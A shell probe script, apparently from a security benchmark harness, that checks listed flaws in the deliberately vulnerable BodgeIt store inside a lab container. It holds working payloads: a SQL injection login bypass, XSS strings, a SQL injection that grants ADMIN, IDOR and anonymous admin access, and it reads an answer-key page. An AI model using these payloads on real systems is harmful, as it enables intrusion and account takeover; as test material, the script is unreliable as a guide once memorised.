#!/bin/sh
# Live verification of every row in targets/bodgeit/TARGET.md, run from inside
# the harness network:  docker run --rm -i --network bodgeit-net \
#   --entrypoint sh curlimages/curl -s < targets/bodgeit/_probe.sh
B=http://target:8080/bodgeit
T=/tmp
s() { tr -d '\r' | tr '\n' ' ' | tr -s ' ' | cut -c1-118; }
row() { printf '%-3s %-58s %s\n' "$1" "$2" "$3"; }

echo "=== 1 MARKER: GET /bodgeit/product.jsp?prodid=1 ==="
c=$(curl -s -o $T/m.html -w '%{http_code}' --max-time 20 "$B/product.jsp?prodid=1")
row 1 "GET product.jsp?prodid=1" "$c $(grep -o '<td>Basic Widget</td>' $T/m.html | head -1)"

echo "=== 2 GET /bodgeit/home.jsp ==="
c=$(curl -s -o $T/h.html -w '%{http_code}' --max-time 20 "$B/home.jsp")
row 2 "GET home.jsp" "$c $(grep -o '<title>The BodgeIt Store</title>' $T/h.html)"

echo "=== 3 seeded login test@thebodgeitstore.com / password ==="
c=$(curl -s -D $T/hd.txt -o $T/l.html -w '%{http_code}' --max-time 20 \
   -d 'username=test@thebodgeitstore.com&password=password' "$B/login.jsp")
row 3 "POST login.jsp (test@..., seeded)" "$c $(grep -o 'You have logged in successfully[^<]*' $T/l.html)"
printf '    set-cookie: %s\n' "$(grep -i '^set-cookie' $T/hd.txt | s)"

echo "=== 4 login SQLi auth bypass ==="
c=$(curl -s -o $T/l2.html -w '%{http_code}' --max-time 20 \
   --data-urlencode "username=x' OR 1=1 OR name='" -d 'password=x' "$B/login.jsp")
row 4 "POST login.jsp username=x' OR 1=1 OR name='" "$c $(grep -o 'You have logged in successfully[^<]*' $T/l2.html)"

echo "=== 5 login error disclosure with debug=true ==="
c=$(curl -s -o $T/l3.html -w '%{http_code}' --max-time 20 \
   -d "username=a'&password=b&debug=true" "$B/login.jsp")
row 5 "POST login.jsp debug=true" "$c $(grep -o 'DEBUG System error: [^<]*' $T/l3.html)"

echo "=== 6 reflected XSS in search ==="
c=$(curl -s -G -o $T/s1.html -w '%{http_code}' --max-time 20 \
   --data-urlencode 'q=<script>alert(1)</script>' "$B/search.jsp")
row 6 "GET search.jsp?q=<script>alert(1)</script>" "$c $(grep -o 'You searched for:</b>.\{0,60\}' $T/s1.html)"

echo "=== 7 NEG search SQLi (quotes escaped) ==="
c=$(curl -s -G -o $T/s2.html -w '%{http_code}' --max-time 20 \
   --data-urlencode "q=' OR '1'='1" "$B/search.jsp")
row 7 "GET search.jsp?q=' OR '1'='1" "$c $(grep -o 'No Results Found\|System error\.' $T/s2.html | head -1)"

echo "=== 8 NEG product.jsp id (Integer.parseInt) ==="
c=$(curl -s -G -o $T/p1.html -w '%{http_code}' --max-time 20 \
   --data-urlencode 'prodid=1 OR 1=1' "$B/product.jsp")
row 8 "GET product.jsp?prodid=1 OR 1=1" "$c $(grep -o 'Product not found\.' $T/p1.html | head -1)"

echo "=== 9 BFLA: admin.jsp with NO credentials ==="
c=$(curl -s -o $T/a1.html -w '%{http_code}' --max-time 20 "$B/admin.jsp")
row 9 "GET admin.jsp (anonymous)" "$c $(grep -o '<td>2</td><td>admin@thebodgeitstore.com</td><td>ADMIN</td>' $T/a1.html)"

echo "=== 10 IDOR: basket.jsp with Cookie b_id=1 (anonymous) ==="
c=$(curl -s -H 'Cookie: b_id=1' -o $T/b1.html -w '%{http_code}' --max-time 20 "$B/basket.jsp")
row 10 "GET basket.jsp Cookie b_id=1 (anon)" "$c $(grep -o '<a href="product.jsp?prodid=[0-9]*">[^<]*</a>' $T/b1.html | head -1)"

echo "=== 11 NEG contact.jsp POST without anticsrf ==="
c=$(curl -s -o $T/c1.html -w '%{http_code}' --max-time 20 \
   --data-urlencode 'comments=<b>no-token</b>' "$B/contact.jsp")
row 11 "POST contact.jsp (no anticsrf)" "$c $(grep -o 'There was a problem with your feedback[^<]*' $T/c1.html | head -1)"

echo "=== 12 stored XSS in contact.jsp (with anticsrf) ==="
curl -s -c $T/j.txt -o /dev/null --max-time 20 -d 'username=qa.probe@example.com&password1=ProbePass1&password2=ProbePass1' "$B/register.jsp"
curl -s -c $T/j.txt -b $T/j.txt -o /dev/null --max-time 20 -d 'username=qa.probe@example.com&password=ProbePass1' "$B/login.jsp"
TOK=$(curl -s -c $T/j.txt -b $T/j.txt --max-time 20 "$B/contact.jsp" | tr -d '\r' | sed -n 's/.*name="anticsrf" value="\([^"]*\)".*/\1/p')
printf '    anticsrf token from contact.jsp form: %s\n' "$TOK"
c=$(curl -s -c $T/j.txt -b $T/j.txt -o $T/c2.html -w '%{http_code}' --max-time 20 \
   --data-urlencode 'comments=<img src=x onerror=alert(1)>' --data-urlencode "anticsrf=$TOK" "$B/contact.jsp")
row 12 "POST contact.jsp comments=<img src=x...>" "$c $(grep -o '<td><img src=x onerror=alert(1)></td>' $T/c2.html | head -1)"

echo "=== 13 SQLi + GET state change on password.jsp (priv-esc) ==="
curl -s -c $T/k.txt -o /dev/null --max-time 20 -d 'username=qa.probe@example.com&password=ProbePass1' "$B/login.jsp"
c=$(curl -s -b $T/k.txt -c $T/k.txt -G -o $T/pw.html -w '%{http_code}' --max-time 20 \
   --data-urlencode "password1=Pr0bePwn', type='ADMIN" --data-urlencode "password2=Pr0bePwn', type='ADMIN" "$B/password.jsp")
row 13 "GET password.jsp?password1=...', type='ADMIN" "$c $(grep -o 'Your password has been changed' $T/pw.html)"
row 13a "  -> DB effect via anon admin.jsp" "$(curl -s --max-time 20 "$B/admin.jsp" | tr -d '\r' | tr -d '\n' | grep -o '<td>[0-9]*</td><td>qa.probe@example.com</td><td>ADMIN</td>' | head -1)"

echo "=== 14 answer key: score.jsp ==="
c=$(curl -s -o $T/sc.html -w '%{http_code}' --max-time 20 "$B/score.jsp")
row 14 "GET score.jsp" "$c $(grep -o '<td>Access someone elses basket\|<td>Change your password via a GET request\|<td>Find hidden content[^<]*' $T/sc.html | head -2 | tr '\n' ' ')"

echo "=== 15 debug=true SQL disclosure in search ==="
c=$(curl -s -G -o $T/s3.html -w '%{http_code}' --max-time 20 --data-urlencode 'q=Widget' --data-urlencode 'debug=true' "$B/search.jsp")
row 15 "GET search.jsp?q=Widget&debug=true" "$c $(grep -o 'SELECT PRODUCT, DESC[^<]\{0,70\}' $T/s3.html | head -1)"

echo "=== 16 advanced.jsp discloses the AES key ==="
c=$(curl -s -o $T/adv.html -w '%{http_code}' --max-time 20 "$B/advanced.jsp")
row 16 "GET advanced.jsp" "$c $(grep -o 'var key = "[a-f0-9-]*"' $T/adv.html)"

echo "=== 17-20 out-of-context / protected paths ==="
for p in "/bodgeit/WEB-INF/web.xml" "/bodgeit/" "/manager/html" "/bodgeit/servlet/InitServlet" "/bodgeit/score.jsp"; do
  printf '    %-30s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 "http://target:8080$p")"
done

echo "=== 21 security headers on a normal page (expect NO x-frame/csp/hsts) ==="
curl -s -D - -o /dev/null --max-time 20 "$B/home.jsp" | tr -d '\r' | grep -vE '^(Date|Content-Length):' | s
echo "=== 22 CORS: Origin supplied, expect no ACAO ==="
curl -s -D - -o /dev/null --max-time 20 -H 'Origin: https://evil.example' "$B/home.jsp" | tr -d '\r' | grep -i 'access-control' || echo "    (no Access-Control-* header in the response)"
